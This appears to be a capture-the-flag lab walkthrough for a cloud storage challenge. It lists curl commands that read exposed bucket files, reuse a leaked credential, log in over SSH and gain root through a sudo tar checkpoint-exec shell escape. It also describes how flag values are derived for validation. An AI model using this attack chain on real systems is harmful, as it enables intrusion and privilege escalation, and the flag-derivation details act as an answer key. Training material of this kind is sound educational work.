# Cloudbreak Pipeline — Bucket — live-platform walkthrough

Verified 2026-12-17 against a real orchestrator-provisioned instance
(docker backend): all 10 real flags obtained via genuine exploitation,
no shortcuts. No bugs found — nothing needed fixing.

```
# S3-compatible endpoint on the published port, SSH on the other.
curl http://<host>:<s3_port>/public-assets/welcome.txt        # Flag 1
curl http://<host>:<s3_port>/public-assets/README.md          # Flag 2
curl http://<host>:<s3_port>/public-assets/logs/deploy.log    # Flag 3 + hint: nimbus-freight-backups bucket

curl http://<host>:<s3_port>/nimbus-freight-backups/README.txt     # Flag 4
curl http://<host>:<s3_port>/nimbus-freight-backups/app-config.json # Flag 5 + leaked storage credential

# nimbus-freight-private correctly denies anonymous access (403) --
# confirmed live. Using the leaked credential as auth:
curl --user <leaked-creds> http://<host>:<s3_port>/nimbus-freight-private/memo.txt                  # Flag 6
curl --user <leaked-creds> http://<host>:<s3_port>/nimbus-freight-private/employee_portal_creds.txt # Flag 7

ssh <recovered-user>@<host> -p <ssh_port>
cat user.txt           # Flag 8
sudo -l                 # -> /usr/bin/tar
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
cat /var/backups/storage_audit.log   # Flag 9 (root-only, via the tar GTFOBins escape)
cat /root/root.txt                   # Flag 10
```

Every flag value matches `HMAC-SHA256(team_secret, "cloudbreak-noob-bucket:<n>")[:10]`
wrapped `HLC{...}`, confirming it validates against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
